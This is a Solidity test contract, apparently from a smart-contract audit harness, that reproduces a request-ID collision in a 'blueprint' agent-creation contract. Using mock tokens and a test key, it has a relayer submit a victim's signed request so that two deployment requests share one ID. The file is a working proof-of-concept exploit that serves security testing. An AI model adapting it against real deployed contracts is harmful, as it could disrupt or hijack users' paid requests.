// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L03_r2 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private constant RELAYER = address(0xBEEF);
    bytes32 private constant P = keccak256("project");
    string private constant PROPOSAL = "proposal";
    string private constant SERVER1 = "https://a";
    string private constant SERVER2 = "https://b";

    function _setup(address user) private {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(P, PROPOSAL, SERVER2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address user = vm.addr(PK);
        _setup(user);

        _victim(user);
        _attacker(RELAYER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.prank(user);
        bytes32 req1 = blueprint.createAgentWithToken(P, PROPOSAL, address(0), SERVER1, address(mockToken));

        bytes memory sig = _sign();
        vm.prank(RELAYER);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeCall(
                blueprint.createAgentWithTokenWithSig,
                (P, PROPOSAL, address(0), SERVER2, address(mockToken), sig)
            )
        );
        assertTrue(ok, "second request reverted - collision precondition unreachable");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "requestID collision");
    }
}
